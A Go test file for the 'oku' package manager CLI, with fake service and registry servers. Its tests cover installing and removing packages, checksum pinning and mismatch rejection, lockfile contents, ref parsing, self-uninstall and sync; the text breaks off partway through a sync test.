package cli_test

import (
	"archive/tar"
	"bufio"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/rand"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/klauspost/compress/zstd"
	"github.com/ulikunitz/xz"

	"aead.dev/minisign"
	"github.com/y3owk1n/oku/internal/cli"
	"github.com/y3owk1n/oku/internal/expose"
	"github.com/y3owk1n/oku/internal/platform"
	"github.com/y3owk1n/oku/internal/sandbox"
	"github.com/y3owk1n/oku/internal/service"
	"github.com/y3owk1n/oku/internal/shellhook"
)

const script = "#!/bin/sh\necho hello from tool\n"

// machine is a throwaway set of oku directories plus a stand-in oku binary.
type machine struct {
	config, data, cache, exe, fixtures string
	opts                               cli.Options
	services                           *fakeServices
}

// fakeServices stands in for launchd or systemd and remembers what oku asked.
type fakeServices struct {
	state map[string]*fakeService
	// failInstall names the services whose Install fails.
	failInstall map[string]bool
	// dieInInstall makes Install panic, which stands in for a killed process.
	dieInInstall bool
	// unavailable is why the machine runs no services, or empty.
	unavailable string
	// exitAfterStart names the services that stop again on the status call
	// after Start, like a program that finds a stale socket.
	exitAfterStart map[string]bool
	// noSession is a login without a graphical session, where an interactive
	// service waits for one, as on Linux.
	noSession bool
}

func (f *fakeServices) Unavailable() string { return f.unavailable }

type fakeService struct {
	def              service.Definition
	enabled, running bool
}

func (f *fakeServices) Install(_ context.Context, d service.Definition, enabled bool) error {
	if f.dieInInstall {
		panic("killed")
	}

	if f.failInstall[d.Name] {
		return fmt.Errorf("the service manager refused %s", d.Name)
	}

	// A job waits for its schedule.
	f.state[d.Name] = &fakeService{
		def: d, enabled: enabled, running: enabled && d.Schedule == nil && !f.waits(d),
	}

	return nil
}

func (f *fakeServices) Remove(_ context.Context, d service.Definition) error {
	delete(f.state, d.Name)

	return nil
}

func (f *fakeServices) Start(_ context.Context, d service.Definition) error {
	f.state[d.Name].running = true

	return nil
}

func (f *fakeServices) Stop(_ context.Context, d service.Definition) error {
	f.state[d.Name].running = false

	return nil
}

func (f *fakeServices) Status(_ context.Context, d service.Definition) (service.Status, error) {
	s, ok := f.state[d.Name]
	if !ok {
		return service.Status{}, nil
	}

	status := service.Status{
		Installed: true, Enabled: s.enabled, Running: s.running,
		Waiting: s.enabled && !s.running && f.waits(d),
	}
	if f.exitAfterStart[d.Name] {
		s.running = false
	}

	return status, nil
}

func (f *fakeServices) waits(d service.Definition) bool { return f.noSession && d.Interactive }

func (f *fakeServices) Logs(context.Context, service.Definition, int) (string, error) {
	return "listening on 8080", nil
}

func (f *fakeServices) File(d service.Definition) string {
	return "/fake/services/" + d.Name
}

func (f *fakeServices) LogHint(d service.Definition) string {
	return "look at /fake/logs/" + d.Name + ".log"
}

// TestMain makes the test binary run as oku when the build sandbox starts it. On
// Linux the sandbox runs the current binary again as "oku sandbox-init", and in a
// test that binary is this one.
func TestMain(m *testing.M) {
	if len(os.Args) > 1 && os.Args[1] == sandbox.InitCommand {
		cmd := cli.NewRootCmd(cli.Options{})
		cmd.SetArgs(os.Args[1:])

		if err := cmd.Execute(); err != nil {
			fmt.Fprintln(os.Stderr, "oku:", err)
			os.Exit(1)
		}

		os.Exit(0)
	}

	// t.TempDir is under /private/var/folders on macOS and /tmp on Linux, which
	// the build sandbox does not let a build read, and some builds read fixtures
	// by path. The sandbox hides only each test's own HOME, so the user's cache
	// directory stays readable.
	if parent := map[string]string{"darwin": "/private/tmp", "linux": cacheDir()}[runtime.GOOS]; parent != "" {
		dir, err := os.MkdirTemp(parent, "oku-test-")
		if err == nil {
			err = os.Setenv("TMPDIR", dir)
		}

		if err != nil {
			fmt.Fprintln(os.Stderr, err)
			os.Exit(1)
		}

		code := m.Run()
		os.RemoveAll(dir)
		os.Exit(code)
	}

	os.Exit(m.Run())
}

func cacheDir() string {
	dir, err := os.UserCacheDir()
	if err != nil || os.MkdirAll(dir, 0o755) != nil {
		return ""
	}

	return dir
}

func newMachine(t *testing.T) machine {
	t.Helper()

	if runtime.GOOS == "windows" {
		// The tests run programs that are sh scripts. The windows-latest job runs
		// .github/scripts/live-windows.ps1 with the real oku.exe instead.
		t.Skip("these tests run sh scripts, and live-windows.ps1 covers Windows")
	}

	root := t.TempDir()
	// The store's packages are read-only, which the test's cleanup cannot delete.
	t.Cleanup(func() { _ = writable(root) })

	// The binary is in a bin directory, so that its man pages, in ../share/man,
	// stay in root.
	m := machine{
		config:   filepath.Join(root, "config", "oku"),
		data:     filepath.Join(root, "data", "oku"),
		cache:    filepath.Join(root, "cache", "oku"),
		exe:      filepath.Join(root, "bin", "oku-binary"),
		fixtures: filepath.Join(root, "fixtures"),
	}

	// WorkDir keeps a stray oku.toml above the repo from turning tests into
	// project runs.
	m.opts = cli.Options{Version: "test", Executable: m.exe, WorkDir: m.fixtures}
	m.opts.FileDownloads = true

	// A real service manager would load agents into the login session of whoever
	// runs the tests.
	m.services = &fakeServices{state: map[string]*fakeService{}}
	m.opts.Services = m.services
	m.opts.Sleep = func(time.Duration) {}

	// The fake registries give no release times, which the real ones do.
	m.opts.UnknownReleaseAge = "allow"

	// OSV lists nothing as malicious, unless a test serves its own answers.
	osvServer(t, &m, nil, false)

	// oku places apps and fonts under HOME, so tests get their own.
	t.Setenv("HOME", filepath.Join(root, "home"))
	must(t, os.MkdirAll(filepath.Join(root, "home"), 0o755))
	t.Setenv("XDG_CONFIG_HOME", filepath.Join(root, "config"))
	t.Setenv("XDG_DATA_HOME", filepath.Join(root, "data"))
	t.Setenv("XDG_CACHE_HOME", filepath.Join(root, "cache"))

	// oku asks gh for a GitHub token, and the user's own login must not reach
	// the test servers.
	t.Setenv("GH_CONFIG_DIR", filepath.Join(root, "gh"))
	t.Setenv("GH_TOKEN", "")
	t.Setenv("GITHUB_TOKEN", "")

	// The hook of the shell that runs the tests leaves its own state behind,
	// which a test's hook would read as the project it came from.
	for _, kv := range os.Environ() {
		if name, _, _ := strings.Cut(kv, "="); strings.HasPrefix(name, "OKU_") {
			t.Setenv(name, "")
			must(t, os.Unsetenv(name))
		}
	}

	must(t, os.MkdirAll(m.fixtures, 0o755))
	must(t, os.MkdirAll(filepath.Dir(m.exe), 0o755))
	must(t, os.WriteFile(m.exe, []byte("binary"), 0o755))

	return m
}

func (m machine) run(t *testing.T, stdin string, args ...string) (string, error) {
	t.Helper()

	var out bytes.Buffer

	cmd := cli.NewRootCmd(m.opts)
	cmd.SetArgs(args)
	cmd.SetIn(strings.NewReader(stdin))
	cmd.SetOut(&out)
	cmd.SetErr(&out)

	err := cmd.Execute()

	return out.String(), err
}

// archive writes a tar.gz holding files and returns its path and sha256.
func (m machine) archive(t *testing.T, name string, files map[string]string) (string, string) {
	t.Helper()

	var buf bytes.Buffer

	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)

	for path, body := range files {
		must(t, tw.WriteHeader(&tar.Header{Name: path, Mode: 0o755, Size: int64(len(body))}))

		_, err := tw.Write([]byte(body))
		must(t, err)
	}

	must(t, tw.Close())
	must(t, gz.Close())

	path := filepath.Join(m.fixtures, name+".tar.gz")
	must(t, os.WriteFile(path, buf.Bytes(), 0o644))

	sum := sha256.Sum256(buf.Bytes())

	return path, hex.EncodeToString(sum[:])
}

// manifest writes an archive holding files and a manifest that points at it.
// artifact is the TOML after url and sha256, such as `bin = ["tool"]`.
func (m machine) manifest(
	t *testing.T,
	name string,
	files map[string]string,
	artifact string,
) string {
	t.Helper()

	archive, sum := m.archive(t, name, files)

	return m.rawManifest(t, name, fmt.Sprintf(
		"[[artifact]]\nurl = \"file://%s\"\nsha256 = \"%s\"\n%s\n", archive, sum, artifact,
	))
}

func (m machine) rawManifest(t *testing.T, name, artifacts string) string {
	t.Helper()

	path := filepath.Join(m.fixtures, name+".toml")
	body := fmt.Sprintf("[package]\nname = %q\n[version]\nvalue = \"1.2.3\"\n%s", name, artifacts)
	must(t, os.WriteFile(path, []byte(body), 0o644))

	return path
}

func (m machine) profile(elem ...string) string {
	return filepath.Join(append([]string{m.data, "profiles", "global", "current"}, elem...)...)
}

// snapshot returns the global list, the lock and the generation the profile
// points at, which is what a command that installs nothing leaves alone.
func (m machine) snapshot(t *testing.T) string {
	t.Helper()

	var state []string

	for _, path := range []string{
		filepath.Join(m.config, "oku.toml"), filepath.Join(m.config, "oku.lock"),
	} {
		data, err := os.ReadFile(path)
		must(t, err)

		state = append(state, string(data))
	}

	target, err := os.Readlink(filepath.Join(m.data, "profiles", "global", "current"))
	must(t, err)

	return strings.Join(append(state, target), "\n")
}

func (m machine) storeEntries(t *testing.T) []string {
	t.Helper()

	entries, err := os.ReadDir(filepath.Join(m.data, "store"))
	if err != nil && !os.IsNotExist(err) {
		t.Fatal(err)
	}

	names := make([]string, 0, len(entries))
	for _, entry := range entries {
		names = append(names, entry.Name())
	}

	return names
}

func must(t *testing.T, err error) {
	t.Helper()

	if err != nil {
		t.Fatal(err)
	}
}

// canClone reports whether a file in from can become a clone in to. It asks
// cp, so a test does not take the answer from the code it checks.
func canClone(t *testing.T, from, to string) bool {
	t.Helper()

	flag := map[string]string{"darwin": "-c", "linux": "--reflink=always"}[runtime.GOOS]
	if flag == "" {
		return false
	}

	src, dst := filepath.Join(from, "oku-clone-probe"), filepath.Join(to, "oku-clone-probe")
	must(t, os.WriteFile(src, []byte("probe"), 0o644))

	defer os.Remove(src)
	defer os.Remove(dst)

	return exec.Command("cp", flag, src, dst).Run() == nil
}

func exists(path string) bool {
	_, err := os.Stat(path)

	return err == nil
}

func TestB1AddedBinRunsFromProfile(t *testing.T) {
	m := newMachine(t)
	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	if out, err := m.run(t, "", "add", ref); err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	out, err := exec.Command(m.profile("bin", "tool")).Output()
	must(t, err)

	if string(out) != "hello from tool\n" {
		t.Fatalf("tool printed %q", out)
	}
}

func TestB2ChecksumMismatchIsRejected(t *testing.T) {
	m := newMachine(t)
	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	body, err := os.ReadFile(ref)
	must(t, err)

	lines := strings.Split(string(body), "\n")
	for i, line := range lines {
		if strings.HasPrefix(line, "sha256") {
			lines[i] = fmt.Sprintf("sha256 = %q", strings.Repeat("0", 64))
		}
	}

	must(t, os.WriteFile(ref, []byte(strings.Join(lines, "\n")), 0o644))

	out, err := m.run(t, "", "add", ref)
	if err == nil || !strings.Contains(err.Error(), "checksum mismatch") {
		t.Fatalf("want checksum mismatch, got %v\n%s", err, out)
	}

	if got := m.storeEntries(t); len(got) != 0 {
		t.Fatalf("store holds %v", got)
	}

	if exists(m.profile()) {
		t.Fatal("a profile generation was activated")
	}
}

func TestB3NoMatchingArtifactNamesHostPlatform(t *testing.T) {
	m := newMachine(t)
	ref := m.rawManifest(t, "tool", fmt.Sprintf(
		"[[artifact]]\nmatch = { os = \"plan9\" }\nurl = \"file:///nowhere\"\nsha256 = %q\nbin = [\"tool\"]\n",
		strings.Repeat("0", 64),
	))

	_, err := m.run(t, "", "add", ref)
	if err == nil || !strings.Contains(err.Error(), platform.Host().String()) {
		t.Fatalf("want an error naming %s, got %v", platform.Host(), err)
	}
}

func TestB4RemoveDropsPackageAndKeepsStorePath(t *testing.T) {
	m := newMachine(t)
	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	_, err = m.run(t, "", "remove", "tool")
	must(t, err)

	if exists(m.profile("bin", "tool")) {
		t.Fatal("tool is still in the profile")
	}

	if got := m.storeEntries(t); len(got) != 1 {
		t.Fatalf("store holds %v, want the one removed package", got)
	}
}

func TestB5ListShowsNameVersionRef(t *testing.T) {
	m := newMachine(t)
	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	out, err := m.run(t, "", "list")
	must(t, err)

	// The ref holds the name too, so the name has to be a cell of its own.
	for line := range strings.Lines(out) {
		if strings.Contains(line, ref) {
			if !slices.Equal(strings.Fields(line), []string{"tool", "1.2.3", ref}) {
				t.Fatalf("want the row tool, 1.2.3 and the ref, got:\n%s", out)
			}

			return
		}
	}

	t.Fatalf("list output lacks %s:\n%s", ref, out)
}

func TestB6FailedInstallLeavesProfileUnchanged(t *testing.T) {
	m := newMachine(t)
	good := m.manifest(t, "good", map[string]string{"good": script}, `bin = ["good"]`)
	broken := m.manifest(t, "broken", map[string]string{"other": script}, `bin = ["missing"]`)

	_, err := m.run(t, "", "add", good)
	must(t, err)

	before, err := os.Readlink(m.profile())
	must(t, err)

	if _, err := m.run(t, "", "add", broken); err == nil {
		t.Fatal("adding a package with a missing bin succeeded")
	}

	after, err := os.Readlink(m.profile())
	must(t, err)

	if before != after {
		t.Fatalf("active generation moved from %s to %s", before, after)
	}

	out, err := m.run(t, "", "list")
	must(t, err)

	if !strings.Contains(out, "good") || strings.Contains(out, "broken") {
		t.Fatalf("list after the failed install:\n%s", out)
	}
}

func TestB7ManAndCompletionsAppearUnderProfileShare(t *testing.T) {
	m := newMachine(t)
	ref := m.manifest(
		t, "tool",
		map[string]string{"tool": script, "doc/tool.1": ".TH", "comp/tool.fish": "complete"},
		"bin = [\"tool\"]\nman = [\"doc/tool.1\"]\ncompletions = { fish = \"comp/tool.fish\" }",
	)

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	for _, path := range []string{
		m.profile("share", "man", "man1", "tool.1"),
		m.profile("share", "completions", "fish", "tool.fish"),
	} {
		if !exists(path) {
			t.Fatalf("%s is missing", path)
		}
	}
}

func TestB8WritesOnlyUnderOkuDirectories(t *testing.T) {
	m := newMachine(t)
	home := t.TempDir()
	t.Cleanup(func() { _ = writable(home) })

	t.Setenv("HOME", home)
	t.Setenv("XDG_CONFIG_HOME", "")
	t.Setenv("XDG_DATA_HOME", "")
	t.Setenv("XDG_CACHE_HOME", "")

	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	allowed := []string{
		filepath.Join(home, ".config", "oku"),
		filepath.Join(home, ".local", "share", "oku"),
		filepath.Join(home, ".cache", "oku"),
	}

	must(t, filepath.WalkDir(home, func(path string, entry os.DirEntry, err error) error {
		if err != nil || entry.IsDir() {
			return err
		}

		for _, dir := range allowed {
			if strings.HasPrefix(path, dir+string(filepath.Separator)) {
				return nil
			}
		}

		t.Errorf("oku wrote %s", path)

		return nil
	}))
}

func TestB9SameBinNameFailsNamingBothPackages(t *testing.T) {
	m := newMachine(t)
	first := m.manifest(t, "first", map[string]string{"tool": script}, `bin = ["tool"]`)
	second := m.manifest(t, "second", map[string]string{"tool": script + "#2\n"}, `bin = ["tool"]`)

	_, err := m.run(t, "", "add", first)
	must(t, err)

	_, err = m.run(t, "", "add", second)
	if err == nil || !strings.Contains(err.Error(), "first") ||
		!strings.Contains(err.Error(), "second") {
		t.Fatalf("want an error naming first and second, got %v", err)
	}
}

func TestB94SelfUninstallRemovesEverythingAfterOneQuestion(t *testing.T) {
	m := newMachine(t)
	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	if _, err := m.run(t, "n\n", "self", "uninstall"); err == nil {
		t.Fatal("answering no did not stop the uninstall")
	}

	if !exists(m.data) || !exists(m.exe) {
		t.Fatal("answering no removed something")
	}

	out, err := m.run(t, "y\n", "self", "uninstall")
	must(t, err)

	if strings.Count(out, "[y/N]") != 1 {
		t.Fatalf("want one question:\n%s", out)
	}

	// The question comes after the list of what goes.
	listed, _, _ := strings.Cut(out, "[y/N]")
	for _, path := range []string{m.data, m.cache, m.exe} {
		if !strings.Contains(listed, path) {
			t.Fatalf("the question does not follow a line naming %s:\n%s", path, out)
		}
	}

	for _, path := range []string{m.data, m.cache, m.config, m.exe} {
		if exists(path) {
			t.Fatalf("%s still exists after the uninstall", path)
		}
	}
}

func TestB96KeepListKeepsGlobalList(t *testing.T) {
	m := newMachine(t)
	list := filepath.Join(m.config, "oku.toml")
	locked := filepath.Join(m.config, "oku.lock")

	must(t, os.MkdirAll(m.config, 0o755))
	must(t, os.WriteFile(list, []byte("[packages]\n"), 0o644))
	must(t, os.WriteFile(locked, nil, 0o644))
	must(t, os.WriteFile(filepath.Join(m.config, "config.toml"), nil, 0o644))

	out, err := m.run(t, "", "self", "uninstall", "--keep-list", "--yes")
	must(t, err)

	for _, path := range []string{list, locked} {
		if !exists(path) {
			t.Fatalf("%s was removed", path)
		}

		if !strings.Contains(out, path) {
			t.Fatalf("output does not say where %s is:\n%s", filepath.Base(path), out)
		}
	}

	if exists(filepath.Join(m.config, "config.toml")) {
		t.Fatal("config.toml was kept")
	}
}

func TestB102UninstallPrintsPathEntryToRemove(t *testing.T) {
	m := newMachine(t)
	bin := m.profile("bin")

	// A PATH without the profile bin gets no such line.
	out, err := m.run(t, "", "self", "uninstall", "--yes")
	must(t, err)

	if strings.Contains(out, "from PATH") {
		t.Fatalf("output names a PATH entry that PATH lacks:\n%s", out)
	}

	t.Setenv("PATH", bin+string(os.PathListSeparator)+os.Getenv("PATH"))

	out, err = m.run(t, "", "self", "uninstall", "--yes")
	must(t, err)

	if !strings.Contains(out, "remove "+bin+" from PATH") {
		t.Fatalf("output does not name the PATH entry:\n%s", out)
	}
}

func TestB10AddAcceptsEveryRefKind(t *testing.T) {
	const commit = "0123456789abcdef0123456789abcdef01234567"

	m := newMachine(t)
	manifestPath := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	body, err := os.ReadFile(manifestPath)
	must(t, err)

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/plain/tool.toml", "/plain/tool@2.toml",
			"/raw/owner/repo/" + commit + "/oku.pkg.toml",
			"/raw/owner/recipes/" + commit + "/packages/tool.toml":
			_, _ = w.Write(body)
		case "/api/repos/owner/repo/commits/HEAD", "/api/repos/owner/recipes/commits/HEAD":
			_, _ = w.Write([]byte(commit))
		default:
			http.NotFound(w, r)
		}
	}))
	defer server.Close()

	m.opts.GitHubAPI = server.URL + "/api"
	m.opts.GitHubRaw = server.URL + "/raw"

	refs := []string{
		manifestPath,
		server.URL + "/plain/tool.toml",
		server.URL + "/plain/tool@2.toml",
		"github:owner/repo",
		"github:owner/recipes#tool",
		// A file whose name starts like a scheme is that file.
		"gihub:tool.toml",
	}

	// add reads a relative ref from the directory oku runs in.
	must(t, os.WriteFile(filepath.Join(m.fixtures, "gihub:tool.toml"), body, 0o644))
	t.Chdir(m.fixtures)

	if _, err := exec.LookPath("git"); err == nil {
		repo := filepath.Join(m.fixtures, "repo")
		must(t, os.MkdirAll(filepath.Join(repo, "recipes"), 0o755))
		must(t, os.WriteFile(filepath.Join(repo, "recipes", "tool.toml"), body, 0o644))

		for _, args := range [][]string{
			{"init", "--quiet"},
			{"add", "."},
			{
				"-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false",
				"commit", "--quiet", "-m", "add",
			},
		} {
			cmd := exec.Command("git", append([]string{"-C", repo}, args...)...)
			cmd.Env = append(os.Environ(), "GIT_CONFIG_GLOBAL="+os.DevNull)

			if out, err := cmd.CombinedOutput(); err != nil {
				t.Fatalf("git %v: %v\n%s", args, err, out)
			}
		}

		refs = append(refs, "git+file://"+repo+"#recipes/tool.toml")
	}

	for _, ref := range refs {
		if out, err := m.run(t, "", "add", ref); err != nil {
			t.Fatalf("add %s: %v\n%s", ref, err, out)
		}

		out, err := m.run(t, "", "list")
		must(t, err)

		if !strings.Contains(out, strings.TrimPrefix(ref, m.fixtures)) {
			t.Fatalf("list does not show %s:\n%s", ref, out)
		}

		_, err = m.run(t, "", "remove", "tool")
		must(t, err)
	}

	// After a file name with an extension, "@" starts a version.
	if _, err := m.run(t, "", "add", server.URL+"/plain/tool.toml@9.9.9"); err == nil ||
		!strings.Contains(err.Error(), "not 9.9.9") {
		t.Fatalf("want @9.9.9 read as a version, got %v", err)
	}

	if _, err := m.run(t, "", "add", "github:owner/missing"); err == nil {
		t.Fatal("adding a repo that does not exist succeeded")
	}

	// oku names what is wrong with an empty # and with a mistyped scheme. For the
	// mistyped one it also lists the schemes it knows.
	for ref, want := range map[string]string{
		"gihub:owner/repo":   "oku knows no ref scheme gihub: and no file has that name\nthe schemes are github:",
		"github:owner/repo#": "nothing follows #",
	} {
		if _, err := m.run(t, "", "add", ref); err == nil || !strings.Contains(err.Error(), want) {
			t.Fatalf("add %s: want %q, got %v", ref, want, err)
		}
	}
}

func TestB11AddWritesListAndLock(t *testing.T) {
	m := newMachine(t)
	listPath := filepath.Join(m.config, "oku.toml")
	lockPath := filepath.Join(m.config, "oku.lock")

	must(t, os.MkdirAll(m.config, 0o755))
	must(
		t,
		os.WriteFile(
			listPath,
			[]byte("# my tools\n[packages]\nother = \"./other.toml\" # keep\n"),
			0o644,
		),
	)

	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	listed, err := os.ReadFile(listPath)
	must(t, err)

	for _, want := range []string{"# my tools", `other = "./other.toml" # keep`, fmt.Sprintf("tool = %q", ref)} {
		if !strings.Contains(string(listed), want) {
			t.Fatalf("oku.toml lacks %q:\n%s", want, listed)
		}
	}

	locked, err := os.ReadFile(lockPath)
	must(t, err)

	for _, want := range []string{"name = 'tool'", "version = '1.2.3'", "manifest_sha256", platform.Host().String(), "sha256 = '"} {
		if !strings.Contains(string(locked), want) {
			t.Fatalf("oku.lock lacks %q:\n%s", want, locked)
		}
	}

	_, err = m.run(t, "", "remove", "tool")
	must(t, err)

	listed, err = os.ReadFile(listPath)
	must(t, err)

	locked, err = os.ReadFile(lockPath)
	must(t, err)

	if strings.Contains(string(listed), "tool =") || strings.Contains(string(locked), "'tool'") {
		t.Fatalf("remove left tool behind:\n%s\n%s", listed, locked)
	}

	if !strings.Contains(string(listed), "# my tools") {
		t.Fatalf("remove dropped the user's comment:\n%s", listed)
	}
}

func TestB14FirstUseChecksumIsPinnedAndEnforced(t *testing.T) {
	m := newMachine(t)
	archive, sum := m.archive(t, "tool", map[string]string{"tool": script})
	ref := m.rawManifest(t, "tool", fmt.Sprintf(
		"[[artifact]]\nurl = \"file://%s\"\nbin = [\"tool\"]\n", archive,
	))

	out, err := m.run(t, "", "add", ref)
	must(t, err)

	if !strings.Contains(out, sum) {
		t.Fatalf("add did not report the pinned checksum:\n%s", out)
	}

	locked, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	if !strings.Contains(string(locked), sum) {
		t.Fatalf("oku.lock lacks the checksum:\n%s", locked)
	}

	// The same URL now serves different bytes, on a machine with an empty store.
	m.archive(t, "tool", map[string]string{"tool": script + "# tampered\n"})
	must(t, removeAll(m.data))
	must(t, removeAll(m.cache))

	_, err = m.run(t, "", "add", ref)
	if err == nil || !strings.Contains(err.Error(), "checksum mismatch") {
		t.Fatalf("want checksum mismatch, got %v", err)
	}
}

func TestB201SHA256URLReadsTheDigestOfTheFileItNames(t *testing.T) {
	m := newMachine(t)
	archive, sum := m.archive(t, "tool", map[string]string{"tool": script})
	wrong := strings.Repeat("1", 64)

	for name, data := range map[string]string{
		"object.json": fmt.Sprintf(`{"other.tar.gz": %q, "dist/tool.tar.gz": %q}`, wrong, sum),
		"array.json": fmt.Sprintf(
			`[{"name": "other.tar.gz", "sha256": %q}, {"name": "tool.tar.gz", "sha256": %q}]`,
			wrong, sum,
		),
		// A line for a file whose name holds the download's comes first.
		"sums.txt": fmt.Sprintf("%s  kubectl-tool.tar.gz\n%s *dist/tool.tar.gz\n", wrong, sum),
		"bsd.txt":  fmt.Sprintf("SHA256 (my-tool.tar.gz) = %s\nSHA256 (tool.tar.gz) = %s\n", wrong, sum),
	} {
		sums := filepath.Join(m.fixtures, name)
		must(t, os.WriteFile(sums, []byte(data), 0o644))

		ref := m.rawManifest(t, "tool", fmt.Sprintf(
			"[[artifact]]\nurl = \"file://%s\"\nsha256_url = \"file://%s\"\nbin = [\"tool\"]\n",
			archive, sums,
		))

		must(t, removeAll(m.data))
		must(t, removeAll(m.cache))
		must(t, removeAll(m.config))

		out, err := m.run(t, "", "add", ref)
		if err != nil || strings.Contains(out, "trusted") {
			t.Fatalf("add with %s: %v\n%s", name, err, out)
		}

		must(t, os.WriteFile(sums, []byte(strings.ReplaceAll(data, sum, wrong)), 0o644))
		must(t, removeAll(m.data))
		must(t, removeAll(m.cache))
		must(t, removeAll(m.config))

		if _, err := m.run(t, "", "add", ref); err == nil {
			t.Fatalf("add with %s accepted a download that differs from the published digest", name)
		}
	}
}

func TestB178SyncOfAnInstalledPackageReadsNoChecksums(t *testing.T) {
	m := newMachine(t)
	archive, sum := m.archive(t, "tool", map[string]string{"tool": script})
	sums := filepath.Join(m.fixtures, "checksums.txt")

	must(t, os.WriteFile(sums, []byte(sum+"  tool.tar.gz\n"), 0o644))

	ref := m.rawManifest(t, "tool", fmt.Sprintf(
		"[[artifact]]\nurl = \"file://%s\"\nsha256_url = \"file://%s\"\nbin = [\"tool\"]\n",
		archive, sums,
	))

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	must(t, os.Remove(sums))

	if out, err := m.run(t, "", "sync"); err != nil {
		t.Fatalf("sync read the checksums of a package the store holds: %v\n%s", err, out)
	}
}

func TestB178ParallelEnvLimitsHowManyPackagesInstallAtOnce(t *testing.T) {
	m := newMachine(t)

	// The server holds a download until another one is in flight, for up to
	// half a second, and counts the most in flight at once.
	var (
		mu             sync.Mutex
		inFlight, most int
	)

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		inFlight++
		most = max(most, inFlight)
		mu.Unlock()

		for deadline := time.Now().Add(500 * time.Millisecond); time.Now().Before(deadline); {
			mu.Lock()
			both := most > 1
			mu.Unlock()

			if both {
				break
			}

			time.Sleep(5 * time.Millisecond)
		}

		mu.Lock()
		inFlight--
		mu.Unlock()

		http.ServeFile(w, r, filepath.Join(m.fixtures, filepath.Base(r.URL.Path)))
	}))
	t.Cleanup(server.Close)

	list := "[packages]\n"

	for _, name := range []string{"one", "two"} {
		_, sum := m.archive(t, name, map[string]string{name: script})
		list += fmt.Sprintf("%s = %q\n", name, m.rawManifest(t, name, fmt.Sprintf(
			"[[artifact]]\nurl = \"%s/%s.tar.gz\"\nsha256 = %q\nbin = [%q]\n", server.URL, name, sum, name,
		)))
	}

	must(t, os.MkdirAll(m.config, 0o755))
	must(t, os.WriteFile(filepath.Join(m.config, "oku.toml"), []byte(list), 0o644))

	// Each sync starts on a new machine, so it downloads both packages.
	syncFresh := func() (string, int) {
		must(t, removeAll(m.data))
		must(t, removeAll(m.cache))

		mu.Lock()
		most = 0
		mu.Unlock()

		out, err := m.run(t, "", "sync")
		if err != nil {
			t.Fatalf("sync: %v\n%s", err, out)
		}

		mu.Lock()
		defer mu.Unlock()

		return out, most
	}

	// By default both download at once, so the server sees two in flight.
	if _, n := syncFresh(); n != 2 {
		t.Fatalf("without OKU_PARALLEL %d downloads were in flight at once, want 2", n)
	}

	t.Setenv("OKU_PARALLEL", "1")

	if out, n := syncFresh(); n != 1 || !strings.Contains(out, "profile now holds 2 packages") {
		t.Fatalf("with OKU_PARALLEL=1 %d downloads were in flight at once, want 1:\n%s", n, out)
	}

	t.Setenv("OKU_PARALLEL", "many")

	for _, command := range []string{"sync", "outdated"} {
		if _, err := m.run(t, "", command); err == nil || !strings.Contains(err.Error(), "OKU_PARALLEL") {
			t.Fatalf("%s: want an error that names OKU_PARALLEL, got %v", command, err)
		}
	}
}

func TestB12SyncMakesProfileMatchListAtLockedVersions(t *testing.T) {
	const first, second = "1111111111111111111111111111111111111111", "2222222222222222222222222222222222222222"

	m := newMachine(t)
	keep := m.manifest(t, "keep", map[string]string{"keep": script}, `bin = ["keep"]`)
	drop := m.manifest(t, "drop", map[string]string{"drop": script}, `bin = ["drop"]`)

	v1, err := os.ReadFile(
		m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`),
	)
	must(t, err)

	v2 := bytes.ReplaceAll(v1, []byte("1.2.3"), []byte("2.0.0"))
	head := first

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/api/repos/owner/repo/commits/HEAD":
			_, _ = w.Write([]byte(head))
		case "/raw/owner/repo/" + first + "/oku.pkg.toml":
			_, _ = w.Write(v1)
		case "/raw/owner/repo/" + second + "/oku.pkg.toml":
			_, _ = w.Write(v2)
		default:
			http.NotFound(w, r)
		}
	}))
	defer server.Close()

	m.opts.GitHubAPI = server.URL + "/api"
	m.opts.GitHubRaw = server.URL + "/raw"

	for _, ref := range []string{keep, drop, "github:owner/repo"} {
		_, err := m.run(t, "", "add", ref)
		must(t, err)
	}

	// Upstream moves on, the user drops a package by hand, and the machine is new.
	head = second

	listPath := filepath.Join(m.config, "oku.toml")
	listed, err := os.ReadFile(listPath)
	must(t, err)

	var kept []string

	for _, line := range strings.Split(string(listed), "\n") {
		if !strings.HasPrefix(line, "drop =") {
			kept = append(kept, line)
		}
	}

	must(t, os.WriteFile(listPath, []byte(strings.Join(kept, "\n")), 0o644))
	must(t, removeAll(m.data))

	out, err := m.run(t, "", "sync")
	if err != nil {
